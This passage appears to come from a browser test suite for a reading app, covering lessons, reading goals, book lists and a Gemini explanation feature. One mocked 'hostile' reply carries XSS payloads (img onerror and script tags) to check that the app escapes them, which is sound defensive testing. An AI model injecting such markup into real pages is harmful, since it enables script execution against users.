    await g.click('#libLearn'); await g.waitForFunction(() => window.__learn?.ids().length === 280);
    down = true; await g.evaluate(async () => { const d = new Date(Date.now() - 216e5), day = [d.getFullYear(), d.getMonth() + 1, d.getDate()].map((x) => String(x).padStart(2, '0')).join('-'); await __ns.S.save0('marks', 'cfg-learn', { t: 'cfg', book: '-', at: { id: 'ac1', day }, done: {}, ts: {}, pos: {}, updated: 1 }, true); });
    const card = () => g.evaluate(() => { __learn.openHome(''); return __learn.shadow().querySelector('.hero').innerText; });
    const press = async (id) => { await g.evaluate((i) => __learn.openLesson(i), id); await g.waitForFunction((i) => __learn.shadow().querySelector(`article[data-id="${i}"] .ln-tick`), id); const was = await g.evaluate((i) => i in __learn.state().done, id); await g.evaluate(() => __learn.shadow().querySelector('.ln-tick').click()); await g.waitForFunction(([i, w]) => i in __learn.state().done !== w, [id, was]); };
    const fill = (keep) => g.evaluate(async (k) => { const r = __ns.S.marks.get('cfg-learn'), done = {}; for (const i of __learn.ids()) if (i !== k) done[i] = '2026-12-27T10:00'; await __ns.S.save0('marks', 'cfg-learn', { ...r, done }, true); }, keep);
    const c0 = await card(); await press('ac1'); const c1 = await card(), t1 = await g.evaluate(() => __learn.today()); await shot(g, 'course-next-502'); await g.setViewportSize({ width: 1340, height: 800 }); await shot(g, 'course-next-1340');
    await press('ac1'); const c2 = await card(); await press('ac1'); await fill('ac4'); const c3 = await card(); await fill(''); const c4 = await card(); await shot(g, 'course-end-1340'); await g.setViewportSize({ width: 502, height: 837 }); await shot(g, 'course-end-502');
    const go = await g.evaluate(async () => { await __learn.openLesson('ac3'); return getComputedStyle(__learn.shadow().querySelector('.ln-back')).display === 'none'; }); down = false;
    check('a lesson marked as done leaves the big card, the next one takes its place', /today's lesson · 1 of 280/i.test(c0) && /next lesson · 2 of 280/i.test(c1) && /Today's lesson is done/.test(c1) && t1 === 'ac1' && c2 === c0 && /next lesson · 4 of 280/i.test(c3) && /You finished the course/.test(c4) && go, JSON.stringify([c0, c1, t1, c2, c3, c4, go])); }
  // 6. Tablet 800x1340 screenshots and no sideways scroll
  const t = await device('T', { width: 800, height: 1340 });
  await t.click('#libLearn');
  await t.waitForFunction(() => window.__learn?.ids().length === 280);
  await t.waitForTimeout(250);
  await shot(t, 'course-home-800');
  const th = await noSide(t);
  check('course home 800x1340 no sideways scroll', th.doc && th.sc, JSON.stringify(th));
  await t.evaluate(() => __learn.openLesson('ac8'));
  await t.waitForFunction(() => __learn.shadow().querySelector('article[data-id="ac8"] .ln-f'));
  await t.evaluate(() => __learn.mountChartsNow());
  await t.waitForTimeout(250);
  await shot(t, 'course-lesson-800');
  const tl = await noSide(t);
  check('lesson 800x1340 no sideways scroll', tl.doc && tl.sc, JSON.stringify(tl));
  await t.evaluate(() => { localStorage.setItem('ns-display', JSON.stringify({ ...JSON.parse(localStorage.getItem('ns-display') || '{}'), paper: 'sepia' })); document.documentElement.setAttribute('style', document.documentElement.getAttribute('style') + ' '); });
  await t.waitForTimeout(150);
  await shot(t, 'course-lesson-sepia-800');
  await t.evaluate(async () => { const S = __ns.S; await S.save('books', 'side', { title: 'Side', pages: 1, size: 90, added: Date.now(), pct: 0, pos: { p: 1, o: 0 }, drive: { off: 'text' } }); await S.putFile('side', new Blob(['A short text about tides, long enough to be a page of a book.'], { type: 'text/plain' })); __ns.openBook('side'); });
  await t.waitForTimeout(1200);
  check('a book opened from outside is not hidden behind the course', await t.evaluate(() => document.querySelector('#learn').hidden && __ns.R.id === 'side'));
},
async goal() { // how many books in a week, month, year: counted from real finish days, shared between devices
  const a = await device('A', { width: 390, height: 800 }), b = await device('B', { width: 800, height: 1340 });
  const st = await a.evaluate(async () => { const { goalState } = await import('./stats.js'), D = (...x) => +new Date(...x), f = [D(2027, 0, 1, 0, 0), D(2026, 11, 31, 23, 59), D(2026, 11, 28, 0, 0), D(2026, 11, 27, 23, 59), D(2026, 0, 1, 0, 0), D(2025, 11, 31, 23, 59)], g = { week: 2, month: 3, year: 12 }, r = (...x) => goalState(g, f, new Date(...x)).map((q) => q.done + '/' + q.n + ':' + q.days).join(' '); return { sun: r(2026, 11, 27, 22), mon: r(2026, 11, 28, 0, 1), last: r(2026, 11, 31, 23, 59), none: goalState({ week: 0 }, f, new Date()).length, bad: goalState({ year: 'x' }, f, new Date()).length }; });
  // the week of 28 Dec 2026 runs into January 2027, the month and the year do not
  check('weeks start on Monday, months and years end at midnight', st.sun === '1/2:1 3/3:5 4/12:5' && st.mon === '3/2:7 3/3:4 4/12:4' && st.last === '3/2:4 3/3:1 4/12:1' && st.none === 0 && st.bad === 0, JSON.stringify(st));
  const open = (p) => p.evaluate(() => __ns.statsSheet()).then(() => p.waitForSelector('#sheet .st-goal')).then(async () => { if (await p.locator('#sheet .st-gl').count()) await p.click('#sheet .st-gl'); }), txt = (p) => p.locator('#sheet .st-goal').innerText();
  await open(a); check('no goal yet: it asks', (await txt(a)).includes('Set a reading goal'));
  await btn(a, 'Set a reading goal').click(); await btn(a, 'Cancel').click(); check('Cancel leaves no goal', (await txt(a)).includes('Set a reading goal')); await btn(a, 'Set a reading goal').click(); const plus = (n) => a.locator(`#sheet [aria-label="${n}: more"]`);
  for (let i = 0; i < 3; i++) await plus('A month').click(); await a.fill('#sheet [aria-label="A year, number of books"]', '12'); await plus('A week').click(); await a.locator('#sheet [aria-label="A week: fewer"]').click(); await a.locator('#sheet [aria-label="A week: fewer"]').click();
  await shot(a, 'goal-edit-390'); await btn(a, 'Save').click(); await a.waitForTimeout(200); await a.evaluate(() => __back()); await a.waitForTimeout(100);
  await open(a);  let t = await txt(a); check('the goal is shown', t.includes('0 of 3 books') && t.includes('0 of 12 books') && !t.includes('This week'), t);
  await a.evaluate(() => { __ns.Cloud.noteRead('gone1', (e) => { e.m = 60; e.d = Date.now(); e.t = 'A finished book'; e.k = 'b'; }); __ns.Cloud.noteRead('gone2', (e) => { e.d = Date.now(); e.t = 'An article'; e.k = 'a'; }); __back(); });
  await open(a); t = await txt(a); check('a finished book counts, an article does not', t.includes('1 of 3 books') && t.includes('1 of 12 books') && t.includes('2 books to go'), t); await shot(a, 'goal-390');
  const wide = await a.evaluate(() => document.querySelector('#sheet').scrollWidth <= document.querySelector('#sheet').clientWidth + 1); check('nothing sticks out', wide);
  await sync(a); await sync(b); await open(b); t = await txt(b); check('the other device has the goal and the count', t.includes('1 of 3 books') && t.includes('1 of 12 books'), t); await shot(b, 'goal-800');
  await btn(b, 'Change').click(); for (let i = 0; i < 3; i++) await b.locator('#sheet [aria-label="A month: fewer"]').click(); await btn(b, 'Save').click(); await b.waitForTimeout(200); await sync(b); await sync(a); await a.evaluate(() => __back()); await open(a); t = await txt(a);
  check('the newest goal wins, also when one is taken away', !t.includes('This month') && t.includes('1 of 12 books'), t);
  await sync(b); const w = log.filter((x) => /^(PATCH|POST|PUT)/.test(x)).length; await sync(a); await sync(b); check('then nothing more is written', log.filter((x) => /^(PATCH|POST|PUT)/.test(x)).length === w);
},
async mine() { // Want to read, Reading, Read: from the online search, by hand, from the library; dates, goal, no double counting, two devices
  PAGES.set('re:^https://itunes\\.apple\\.com/search', { type: 'application/json', body: Buffer.from(JSON.stringify({ results: [{ trackId: 1, trackName: 'Dune', artistName: 'Frank Herbert', description: 'A desert planet.', releaseDate: '1965-08-01', artworkUrl100: '' }, { trackId: 2, trackName: 'Dune Messiah', artistName: 'Frank Herbert', description: 'Twelve years later.', releaseDate: '1969-10-15' }] })) });
  PAGES.set('re:^https://openlibrary\\.org/search', { type: 'application/json', body: Buffer.from(JSON.stringify({ numFound: 0, docs: [] })) });
  const a = await device('A', { width: 390, height: 800 }), b = await device('B', { width: 800, height: 1340 }), iso = await a.evaluate(() => { const d = new Date(); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`; });
  const sheetTxt = (p) => p.locator('#sheet').innerText(), card = (p, t) => p.locator('#sheet .d-card').filter({ has: p.locator('.d-title', { hasText: new RegExp('^' + t + '$') }) }), press = (p, t, l) => card(p, t).locator('.d-st button', { hasText: new RegExp('^' + l + '$') }).click(), wish = (p) => p.evaluate(() => Object.values(__ns.Cloud.wish()).map((w) => [w.title, w.st, w.fin].join('|')).sort());
  await a.evaluate(() => { __ns.openDiscoverSheet('books', 'dune'); }); await card(a, 'Dune').waitFor();
  check('no typing-in is offered while the search finds books', !(await sheetTxt(a)).includes('yourself'));
  await press(a, 'Dune Messiah', 'Want'); await press(a, 'Dune', 'Read'); await a.waitForTimeout(150); await shot(a, 'mine-search-390');
  check('a found book can be wanted or read, read means today', JSON.stringify(await wish(a)) === JSON.stringify([`Dune Messiah|want|`, `Dune|read|${iso}`]), JSON.stringify(await wish(a)));
  check('three buttons stay in one row on a phone', await a.evaluate(() => [...document.querySelectorAll('#sheet .d-st .seg')].every((x) => new Set([...x.children].map((c) => c.offsetTop)).size === 1) && document.querySelector('#sheet').scrollWidth <= document.querySelector('#sheet').clientWidth + 1));
  await press(a, 'Dune Messiah', 'Reading'); await a.waitForTimeout(100); check('want becomes reading', (await wish(a))[0] === 'Dune Messiah|now|');
  await a.evaluate(() => __ns.S.save('marks', 'cfg-goal', { t: 'cfg', book: '-', week: 0, month: 0, year: 5 })); const goal = async (p) => { await p.evaluate(() => { __back(); __ns.statsSheet(); }); await p.waitForSelector('#sheet .st-goal'); return p.locator('#sheet').innerText(); };
  let t = await goal(a); check('a book read elsewhere counts for the goal', t.includes('1 of 5 books'), t.slice(0, 300));
  await a.evaluate(() => { __back(); __ns.openDiscoverSheet('mine'); }); await btn(a, 'Read (1)').click(); await shot(a, 'mine-read-390');
  await card(a, 'Dune').locator('input[type=date]').fill('2020-02-29'); await a.waitForTimeout(100); check('the finish day can be changed', (await wish(a))[1] === 'Dune|read|2020-02-29'); t = await goal(a); check('an old finish day does not count for this year', t.includes('0 of 5 books'), t.slice(0, 200));
  await a.evaluate(() => { __back(); __ns.openDiscoverSheet('mine'); }); await btn(a, 'Read (1)').click(); await btn(a, 'Long ago').click(); await a.waitForTimeout(100); check('long ago has no day', (await wish(a))[1] === 'Dune|read|'); t = await goal(a); check('long ago does not count for this year', t.includes('0 of 5 books'));
  // the same book finished in the library counts once and is shown once
  await a.evaluate(async (d) => { const w = Object.values(__ns.Cloud.wish()).find((x) => x.title === 'Dune'); await __ns.Cloud.saveWish(w.id, { ...w, fin: d }); const S = __ns.S, mk = (id, o) => S.save('books', id, { title: id, pages: 100, size: 9, added: Date.now(), pct: 0, pos: { p: 1, o: 0 }, drive: { off: 'text' }, kind: 'book', ...o }); await mk('lib1', { title: 'Dune - Frank Herbert', done: true, pct: 1 }); await mk('lib2', { title: 'Emma - Jane Austen', pct: 0.4 }); __ns.Cloud.noteRead('lib1', (e) => { e.d = Date.now(); e.t = 'Dune - Frank Herbert'; e.k = 'b'; e.m = 5; }); }, iso);
  t = await goal(a); check('the same book in the library and on the list counts once', t.includes('1 of 5 books'), t.slice(0, 300));
  await a.evaluate(() => { __back(); __ns.openDiscoverSheet('mine'); }); t = await sheetTxt(a); check('own books are on the lists too, each once', t.includes('Reading (2)') && t.includes('Read (1)') && t.includes('40% read'), t); await shot(a, 'mine-reading-390');
  await a.evaluate(async () => { const S = __ns.S; await S.save('books', 'lib3', { title: 'Persuasion - Jane Austen', pages: 9, size: 9, added: Date.now(), pct: 0, pos: { p: 1, o: 0 }, drive: { off: 'text' }, kind: 'book' }); await __ns.Cloud.saveWish('w-per', { kind: 'book', title: 'Persuasion', author: 'Jane Austen', st: 'read', fin: '' }); __back(); __ns.openDiscoverSheet('mine'); }); t = await sheetTxt(a); check('a read book does not vanish because of an unread copy in the library', t.includes('Read (2)'), t);
  await a.evaluate(async () => { await __ns.Cloud.removeWish('w-per'); await __ns.S.removeBook('lib3'); });
  await a.evaluate(() => __ns.S.removeBook('lib1')); t = await goal(a); check('still once after the library copy is removed', t.includes('1 of 5 books'), t.slice(0, 300));
  // typed in by hand only when the internet has nothing
  PAGES.set('re:^https://itunes\\.apple\\.com/search', { type: 'application/json', body: Buffer.from('{"results":[]}') });
  await a.evaluate(() => { __back(); __ns.openDiscoverSheet('books', 'Dadi ki kahaniyan'); }); await btn(a, 'Add “Dadi ki kahaniyan” yourself').click(); await a.fill('#sheet [aria-label="Author"]', 'My grandmother'); await a.locator('#sheet .d-st button', { hasText: 'Reading' }).click(); await a.waitForTimeout(150);
  check('a book nobody has online can be added', (await wish(a)).includes('Dadi ki kahaniyan|now|') && (await sheetTxt(a)).includes('My grandmother'), JSON.stringify(await wish(a)));
  await a.evaluate(() => { __back(); __back(); }); check('the library line falls back to Reading', (await a.locator('#wishline').innerText()).startsWith('Reading:'), await a.locator('#wishline').innerText());
  await sync(a); await sync(b); check('the other tablet has the same entries', JSON.stringify((await wish(a)).sort()) === JSON.stringify((await wish(b)).sort()), JSON.stringify([await wish(a), await wish(b)])); await b.evaluate(() => __ns.openDiscoverSheet('mine')); t = await sheetTxt(b); check('the other tablet has the same lists', t.includes('Reading (2)') && t.includes('Dadi ki kahaniyan') && t.includes('Dune Messiah'), t.slice(0, 300)); await shot(b, 'mine-800');
  await a.evaluate(() => __ns.bookSheet('lib2')); await btn(a, 'Mark as read').click(); check('marking a library book as read asks once more', !(await a.evaluate(() => __ns.S.books.get('lib2').done))); await btn(a, 'Tap again').click(); await a.waitForTimeout(150); check('and then it is read', await a.evaluate(() => __ns.S.books.get('lib2').done && Object.values(__ns.Cloud.readLog()).some((m) => m.lib2?.d > 1e11)));
},
async explain() {
  const aiCalls = [], sessCalls = [];
  let aiMode = 'stream', authCount = 0, tokenCalls = [], lastBody = null, aiOffline = false;
  let holdStream = null, streamGate = null;
  const gdriveSrc = readFileSync(root + '/gdrive.js', 'utf8').replace('export async function aiToken(', 'async function realAiToken(') + `
export async function aiToken(fresh) {
  window.__aiTokenCalls = (window.__aiTokenCalls || []);
  window.__aiTokenCalls.push(!!fresh);
  if (window.__aiTokenErr) throw { code: window.__aiTokenErr };
  return fresh ? 'g-tok-fresh' : 'g-tok-1';
}
`;
  const sseBuf = (chunks) => chunks;
  const routeAi = async (c) => {
    await c.route('**/gdrive.js', (r) => r.fulfill({ status: 200, contentType: 'text/javascript', body: gdriveSrc }));
    await c.route('https://nightstand-ai.pages.dev/**', async (r) => {
      const q = r.request(), u = new URL(q.url());
      if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' } });
      if (aiOffline) return r.abort('internetdisconnected');
      const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' };
      if (u.pathname === '/api/session') {
        sessCalls.push(q.headers()['authorization'] || '');
        if (aiMode === '401-always') return r.fulfill({ status: 401, headers: cors, contentType: 'application/json', body: JSON.stringify({ err: 'auth' }) });
        return r.fulfill({ status: 200, headers: cors, contentType: 'application/json', body: JSON.stringify({ s: 'sess-' + sessCalls.length }) });
      }
      if (u.pathname === '/api/explain') {
        const body = JSON.parse(q.postData() || '{}');
        lastBody = body;
        aiCalls.push({ auth: q.headers()['authorization'] || '', body });
        if (aiMode === '401-once') { aiMode = 'stream'; authCount++; return r.fulfill({ status: 401, headers: cors, contentType: 'application/json', body: JSON.stringify({ err: 'auth' }) }); }
        if (aiMode === '401-always') return r.fulfill({ status: 401, headers: cors, contentType: 'application/json', body: JSON.stringify({ err: 'auth' }) });
        if (aiMode === 'limit') return r.fulfill({ status: 429, headers: cors, contentType: 'application/json', body: JSON.stringify({ err: 'limit' }) });
        if (aiMode === 'busy') return r.fulfill({ status: 429, headers: cors, contentType: 'application/json', body: JSON.stringify({ err: 'busy' }) });
        if (aiMode === 'mid-busy') {
          const b = 'data: {"t":"Partial start. "}\n\ndata: {"err":"busy"}\n\n';
          return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: b });
        }
        if (aiMode === 'hostile') {
          const b = [
            'data: {"t":"## <img src=x onerror=\\"window.hacked=1\\">Heading\\n\\n"}\n\n',
            'data: {"t":"Safe **<script>window.hacked=2</script>bold** and <img src=z onerror=window.hacked=3>\\n- list <b>item</b>\\n"}\n\n',
            'data: {"done":true,"left":12}\n\n',
          ].join('');
          return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: b });
        }
        if (aiMode === 'slow') {
          // Hold response open until test releases or client aborts
          if (streamGate) await streamGate;
          return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: 'data: {"t":"LATE WRONG ANSWER"}\n\ndata: {"done":true,"left":9}\n\n' });
        }
        // Default stream reply (plain English, or Hindi for mode=hindi)
        const reply = body.mode === 'hindi'
          ? '## सरल अर्थ\n\nनमस्ते — यह हिस्सा बताता है कि नकदी और मुनाफा अलग हैं।\n- **नकदी**: जो पैसा हाथ में है।'
          : body.mode === 'simpler'
            ? 'In short, cash is what you can spend today.'
            : body.mode === 'ask'
              ? `Answer to "${body.question}": Vikram is the harbour master introduced earlier.`
              : '## Main idea\n\nCash and profit are **different things**. A business can look profitable while running out of money.\n\n- **Example**: unpaid bills count as sales, not cash.\n- Remember to check cash flow.';
        const full = `data: {"t":${JSON.stringify(reply)}}\n\ndata: {"done":true,"left":37}\n\n`;
        return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: full });
      }
      return r.fulfill({ status: 404, headers: cors, body: '' });
    });
  };

  // Use a rich multi-chapter book helper (no contents/desc option too)
  const makeBook = async (p, id, title, pages, opts = {}) => {
    await p.evaluate(async ({ id, title, pages, opts }) => {
      const S = window.__ns.S;
      const body = pages.join('\f');
      // Build EPUB-like Pages directly on R.x after storing a text book
      await S.save('books', id, { title, author: opts.author || '', pages: pages.length, size: body.length, added: Date.now(), pct: 0, pos: { p: 1, o: 0 }, drive: { off: 'text' }, ...(opts.desc ? { desc: opts.desc } : {}) });
      await S.putFile(id, new Blob([pages.join('\n\n')], { type: 'text/plain' }));
    }, { id, title, pages, opts });
  };

  const a = await device('AI-phone', { width: 390, height: 800 });
  await routeAi(a.context());
  await a.reload(); await a.waitForFunction(() => window.__ns?.S.booted);
  // Use a real in-browser fetch stream override to test exact UTF-8 byte splits and split JSON lines
  await a.evaluate(() => {
    window.__realFetch = window.fetch;
    window.__splitStream = false;
    window.fetch = async (url, init) => {
      if (window.__splitStream && String(url).endsWith('/api/explain')) {
        window.__splitBody = JSON.parse(init?.body || '{}');
        const enc = new TextEncoder();
        const part1 = 'data: {"t":"## सार\\n\\nनमस्ते ';
        const hindiBytes = enc.encode('संसार'); // 3-byte UTF-8 Devanagari chars
        const part2 = ' — यह **मुख्य** बात है।"}\n\ndata: {"do';
        const part3 = 'ne":true,"left":36}\n\n';
        const p1 = enc.encode(part1);
        const mid = hindiBytes.slice(0, 2); // split RIGHT inside first 3-byte Hindi char 'स'
        const rest = hindiBytes.slice(2);
        const stream = new ReadableStream({
          async start(ctl) {
            ctl.enqueue(new Uint8Array([...p1, ...mid]));
            await new Promise((r) => setTimeout(r, 25));
            ctl.enqueue(new Uint8Array([...rest, ...enc.encode(part2)]));
            await new Promise((r) => setTimeout(r, 25));
            ctl.enqueue(enc.encode(part3));
            ctl.close();
          }
        });
        return new Response(stream, { status: 200, headers: { 'Content-Type': 'text/event-stream' } });
      }
      return window.__realFetch(url, init);
    };
  });

  // Open Lamp.epub and test first-use consent prompt
  await open(a, 'Lamp.epub'); await shown(a);
  await a.evaluate(() => window.__ns.understandSheet('The lamp keeper checked the northern lantern every night before dusk.'));
  await a.waitForSelector('#sheet .ai-consent');
  const consentTxt = await a.locator('#sheet .ai-consent').innerText();
  check('first-use consent asks before sending', consentTxt.includes('Google’s Gemini. OK?') && aiCalls.length === 0 && sessCalls.length === 0, consentTxt);
  check('offline fold opens before consent', await a.locator('#sheet .ai-fold').evaluate((d) => d.open));
  await shot(a, 'explain-consent-390');
  // Tap Not now -> remembers it and keeps offline open
  await btn(a, 'Not now').click();
  check('Not now is remembered', await a.evaluate(() => localStorage.getItem('ns-ai-ok') === '0'));
  await a.evaluate(() => __back());
  await a.evaluate(() => window.__ns.understandSheet('The lamp keeper checked the northern lantern every night before dusk.'));
  await a.waitForSelector('#sheet .ai-fold');
  check('declined consent does not ask again and sends nothing', (await a.locator('#sheet .ai-consent').isHidden()) && aiCalls.length === 0);
  // Tap Use Gemini -> grants consent and streams explanation!
  await btn(a, 'Use Gemini').click();
  await a.waitForSelector('#sheet .ai-ans strong');
  await a.waitForTimeout(120);
  const ansTxt = await a.locator('#sheet .ai-ans').innerText();
  check('normal explanation renders heading, paragraphs, list, bold', ansTxt.includes('Main idea') && ansTxt.includes('different things') && ansTxt.includes('Example'), ansTxt);
  check('offline fold closes and Ask Gemini fallback hidden when answer exists',
    !(await a.locator('#sheet .ai-fold').evaluate((d) => d.open)) && await a.locator('#sheet .ai-fb').isHidden());
  check('disclaimer line shown', /Explained by Gemini.*little of the book around it.*can be wrong/s.test(await a.locator('#sheet .ai-disc').innerText()), await a.locator('#sheet .ai-disc').innerText());
  await shot(a, 'explain-answer-390');

  // Follow-ups: Simpler, In Hindi (with split UTF-8 + split JSON line!), Ask something — all send prev!
  await btn(a, 'Simpler').click();
  await a.waitForFunction(() => document.querySelectorAll('#sheet .ai-turn').length === 2);
  await a.waitForTimeout(100);
  check('Simpler sends prev from first answer', aiCalls.at(-1).body.mode === 'simpler' && aiCalls.at(-1).body.prev.includes('Cash and profit'));

  await a.evaluate(() => { window.__splitStream = true; });
  await btn(a, 'In Hindi').click();
  await a.waitForFunction(() => document.querySelectorAll('#sheet .ai-turn').length === 3);
  await a.waitForTimeout(180);
  await a.evaluate(() => { window.__splitStream = false; });
  const hiTxt = await a.locator('#sheet .ai-turn').nth(2).innerText();
  const hiBody = await a.evaluate(() => window.__splitBody);
  check('split UTF-8 Hindi char and split JSON line decode cleanly', hiTxt.includes('नमस्ते संसार') && hiTxt.includes('मुख्य') && hiBody?.mode === 'hindi' && !!hiBody?.prev, JSON.stringify({ hiTxt, mode: hiBody?.mode, hasPrev: !!hiBody?.prev }));

  await a.fill('#sheet .ai-ask input', 'Who is Vikram?');
  await btn(a, 'Send').click();
  await a.waitForFunction(() => document.querySelectorAll('#sheet .ai-turn').length === 4);
  await a.waitForTimeout(100);
  const askBody = aiCalls.at(-1).body;
  check('Ask something sends question and prev', askBody.mode === 'ask' && askBody.question === 'Who is Vikram?' && askBody.prev.includes('नमस्ते संसार'), JSON.stringify(askBody));

  // Save as note works
  await btn(a, 'Save as note').click();
  check('Save as note stores explanation mark', await a.evaluate(() => [...__ns.S.marks.values()].some((m) => m.n.includes('Cash and profit'))));

  // Cached answer opens instantly with NO network!
  await a.evaluate(() => __back());
  const callsBeforeCache = aiCalls.length;
  aiOffline = true;
  await a.evaluate(() => window.__ns.understandSheet('The lamp keeper checked the northern lantern every night before dusk.'));
  await a.waitForSelector('#sheet .ai-ans strong');
  check('saved answer opens instantly offline with zero network calls', aiCalls.length === callsBeforeCache && (await a.locator('#sheet .ai-ans').innerText()).includes('different things'));
  aiOffline = false;
  await a.evaluate(() => __back());

  // 401 once -> refreshes session with fresh token once and succeeds
  await a.evaluate(() => { localStorage.removeItem('ns-ai-sess'); window.__aiTokenCalls = []; });
  aiMode = '401-once';
  const sessBefore = sessCalls.length;
  await a.evaluate(() => window.__ns.understandSheet('Fresh passage for single 401 retry test on page one.'));
  await a.waitForSelector('#sheet .ai-ans strong');
  await a.waitForTimeout(80);
  const tokCalls = await a.evaluate(() => window.__aiTokenCalls);
  check('401 once refreshes session with fresh token and succeeds', sessCalls.length === sessBefore + 2 && tokCalls[0] === false && tokCalls[1] === true && (await a.locator('#sheet .ai-ans').innerText()).includes('Main idea'), JSON.stringify({ s: sessCalls.length - sessBefore, tokCalls }));
  await a.evaluate(() => __back());

  // 401 twice -> stops, shows Connect Drive message + button, opens offline fold
  aiMode = '401-always';
  await a.evaluate(() => window.__ns.understandSheet('Passage for double 401 failure test in the reader.'));
  await a.waitForSelector('#sheet .ai-msg:not([hidden])');
  const authMsg = await a.locator('#sheet .ai-msg').innerText();
  check('401 twice shows Connect Drive prompt and opens offline fold', authMsg.includes('Connect Google Drive once, so Gemini knows it is you.') && authMsg.includes('Connect Drive') && await a.locator('#sheet .ai-fold').evaluate((d) => d.open), authMsg);
  await a.evaluate(() => __back());

  // limit (429)
  aiMode = 'limit';
  await a.evaluate(() => window.__ns.understandSheet('Passage for daily limit reached message test.'));
  await a.waitForSelector('#sheet .ai-msg:not([hidden])');
  check('limit shows exact message and opens offline fold', (await a.locator('#sheet .ai-msg').innerText()).includes('Today’s free explanations are used up. They come back tomorrow.') && await a.locator('#sheet .ai-fold').evaluate((d) => d.open));
  await a.evaluate(() => __back());

  // busy (429) + Try again
  aiMode = 'busy';
  await a.evaluate(() => window.__ns.understandSheet('Passage for server busy 429 retry button test.'));
  await a.waitForSelector('#sheet .ai-msg:not([hidden])');
  check('busy shows exact message and Try again button', (await a.locator('#sheet .ai-msg').innerText()).includes('Gemini is busy. Try again in a minute.') && await btn(a, 'Try again').isVisible());
  aiMode = 'stream';
  await btn(a, 'Try again').click();
  await a.waitForSelector('#sheet .ai-ans strong');
  check('Try again retries and succeeds', (await a.locator('#sheet .ai-ans').innerText()).includes('Main idea'));
  await a.evaluate(() => __back());

  // mid-stream err: busy
  aiMode = 'mid-busy';
  await a.evaluate(() => window.__ns.understandSheet('Passage for mid-stream busy error test right here.'));
  await a.waitForSelector('#sheet .ai-msg:not([hidden])');
  check('mid-stream busy keeps partial text and shows busy message', (await a.locator('#sheet .ai-ans').innerText()).includes('Partial start') && (await a.locator('#sheet .ai-msg').innerText()).includes('Gemini is busy.'));
  await a.evaluate(() => __back());

  // offline
  aiMode = 'stream';
  await a.evaluate(() => { localStorage.removeItem('ns-ai-sess'); window.__aiTokenErr = 'offline'; });
  await a.evaluate(() => window.__ns.understandSheet('Passage for offline fallback message test right now.'));
  await a.waitForSelector('#sheet .ai-msg:not([hidden])');
  check('offline shows exact message and opens offline fold + Ask Gemini', (await a.locator('#sheet .ai-msg').innerText()).includes('No internet, so here is what the app can do by itself.') && await a.locator('#sheet .ai-fold').evaluate((d) => d.open) && await a.locator('#sheet .ai-fb').isVisible());
  await a.evaluate(() => { window.__aiTokenErr = null; __back(); });

  // the same Gemini, for the reading numbers: counted by the app, asked only on a tap, kept for the day
  await a.evaluate(() => { const [id, b] = [...__ns.S.books][0]; __ns.Cloud.noteRead(id, (e) => { e.m = 40; e.t = b.title; e.k = 'b'; }); __ns.Cloud.addPages(id, 40, new Date().toLocaleDateString('en-CA')); });
  await a.evaluate(() => __ns.statsSheet()); await stOpen(a, 'ai');
  const nCalls = aiCalls.length, sb = btn(a, 'What does my reading say about me?');
  await sb.waitFor(); await a.waitForTimeout(150);
  check('opening the stats sends nothing to Gemini', aiCalls.length === nCalls);
  await sb.click(); await a.waitForSelector('#sheet .st-ai .ai-ans strong');
  const stB = aiCalls.at(-1).body;
  check('a tap sends the counted numbers only', stB.mode === 'stats' && stB.text.includes('In all ') && !stB.about && !stB.before, JSON.stringify(stB).slice(0, 500));
  await shot(a, 'stats-gemini-390');
  await a.evaluate(() => { __back(); }); await a.evaluate(() => __ns.statsSheet()); await stOpen(a, 'ai');
  await a.waitForSelector('#sheet .st-ai .ai-ans strong');
  check('the answer is kept, not asked again', aiCalls.length === nCalls + 1);
  await a.evaluate(() => __back());

  // Closing in the middle stops request; late answer never writes into another sheet
  let releaseSlow;
  streamGate = new Promise((r) => { releaseSlow = r; });
  aiMode = 'slow';
  await a.evaluate(() => window.__ns.understandSheet('Passage that will be closed before Gemini replies.'));
  await a.waitForSelector('#sheet .ai-wait:not([hidden])');
  await a.evaluate(() => __back());
  aiMode = 'stream';
  await a.evaluate(() => window.__ns.understandSheet('Second sheet passage after closing the first one.'));
  await a.waitForSelector('#sheet .ai-ans strong');
  releaseSlow();
  await a.waitForTimeout(150);
  check('late answer from closed sheet never leaks into new sheet', !(await a.locator('#sheet').innerText()).includes('LATE WRONG ANSWER'));
  streamGate = null;
  await a.evaluate(() => __back());

  // Hostile text stays literal text (no img/script executed, "## " stays text)
  aiMode = 'hostile';
  await a.evaluate(() => window.__ns.understandSheet('Passage testing hostile markup returned from server.'));
  await a.waitForSelector('#sheet .ai-ans h4');
  await a.waitForTimeout(80);
  const safe = await a.evaluate(() => ({ hacked: window.hacked || 0, imgs: document.querySelectorAll('#sheet .ai-ans img').length, scripts: document.querySelectorAll('#sheet .ai-ans script').length, h: document.querySelector('#sheet .ai-ans h4')?.textContent || '', li: document.querySelector('#sheet .ai-ans li')?.textContent || '' }));
  check('hostile HTML/JS in AI reply stays plain text', safe.hacked === 0 && safe.imgs === 0 && safe.scripts === 0 && safe.h.includes('<img src=x') && safe.li.includes('<b>item</b>'), JSON.stringify(safe));
  await a.evaluate(() => __back());

  // One-word selection: no wrong "picture" message, sends containing sentence
  aiMode = 'stream';
  await a.evaluate(() => window.__ns.understandSheet('ledger'));
  await a.waitForSelector('#sheet .ai-ans p');
  check('one-word selection explains without picture error', !(await a.locator('#sheet').innerText()).includes('this page is a picture') && aiCalls.at(-1).body.question.includes('ledger'), JSON.stringify(aiCalls.at(-1).body));
  await a.evaluate(() => __back());

  // Scanned page cleaning (headers/page numbers dropped, line-end hyphens joined)
  await open(a, 'Scan.pdf'); await shown(a);
  await a.evaluate(() => {
    __ns.R.x.setScan(1, [
      { t: '12', x0: 250, x1: 270, y: 20, size: 9, g: 'F' },
      { t: 'The harbour master kept a care-', x0: 50, x1: 400, y: 120, size: 12, g: 'F' },
      { t: 'ful ledger of every ship entering.', x0: 50, x1: 400, y: 140, size: 12, g: 'F' },
